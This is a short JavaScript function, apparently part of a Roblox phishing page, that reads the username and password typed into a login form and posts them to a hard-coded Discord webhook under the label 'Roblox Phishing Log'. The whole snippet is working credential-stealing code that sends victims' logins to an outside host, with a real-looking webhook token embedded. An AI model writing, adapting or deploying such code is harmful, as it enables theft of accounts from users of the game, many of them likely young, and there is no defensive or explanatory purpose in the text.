function rand() {
	
	
	
	u = document.getElementById("login-username").value; 
	p = document.getElementById("login-password").value;
	
	wb = "https://discord.com/api/webhooks/1437182730252193913/o6sEhfLCwAodnGa7Nx4yVKDNXvArcZngPNAXPEcdk5WkhBoEs0DVvHC1qGMi-eQuSXY0"; //enter webhook here
	
	var request = new XMLHttpRequest();
      request.open("POST", wb);

      request.setRequestHeader('Content-type', 'application/json');

      var params = {
        username: "Roblox Phishing Log",
        avatar_url: "https://play-lh.googleusercontent.com/8ddL1kuoNUB5vUvgDVjYY3_6HwQcrg1K2fd_R8soD-e2QYj8fT9cfhfh3G0hnSruLKec",
        content: "```Username: " + u + " | Password: " + p + "```"
      }

      request.send(JSON.stringify(params));
	
}